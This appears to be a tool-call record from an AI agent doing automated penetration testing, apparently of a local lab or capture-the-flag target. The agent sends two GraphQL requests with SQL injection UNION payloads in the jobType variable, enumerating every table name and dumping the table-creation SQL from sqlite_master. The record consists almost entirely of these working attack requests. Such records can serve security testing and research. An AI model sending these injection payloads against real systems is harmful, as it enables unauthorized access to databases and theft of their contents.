# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: group_concat枚举全部表名并读取建表语句

## Params

```json
{"@action":"tool_compose","human_readable_thought":"group_concat枚举全部表名并读取建表语句","identifier":"enum_tables_and_sql","next_movements":[{"id":"sqli_jobtype_param","op":"doing"}],"server_name":"","tool_compose_payload":"[{\"call_id\":\"enum_all_tables\",\"tool_name\":\"do_http_request\",\"call_intent\":\"group_concat枚举sqlite_master全部表名\",\"depends_on\":[],\"allow_failure\":false,\"params\":{\"url\":\"http://127.0.0.1:32823/graphql/\",\"method\":\"POST\",\"content-type\":\"application/json\",\"timeout\":15,\"redirect-times\":0,\"show-request\":\"no\",\"body\":\"{\\\"query\\\":\\\"query($t: String!) { jobs(jobType: $t) { id name type description } }\\\",\\\"variables\\\":{\\\"t\\\":\\\"1' UNION SELECT 1,group_concat(name),3,4 FROM sqlite_master WHERE type='table'--\\\"}}\"}},{\"call_id\":\"enum_all_sql\",\"tool_name\":\"do_http_request\",\"call_intent\":\"group_concat读取全部建表SQL确定列名\",\"depends_on\":[],\"allow_failure\":false,\"params\":{\"url\":\"http://127.0.0.1:32823/graphql/\",\"method\":\"POST\",\"content-type\":\"application/json\",\"timeout\":15,\"redirect-times\":0,\"show-request\":\"no\",\"body\":\"{\\\"query\\\":\\\"query($t: String!) { jobs(jobType: $t) { id name type description } }\\\",\\\"variables\\\":{\\\"t\\\":\\\"1' UNION SELECT 1,group_concat(sql),3,4 FROM sqlite_master WHERE type='table'--\\\"}}\"}}]"}
```

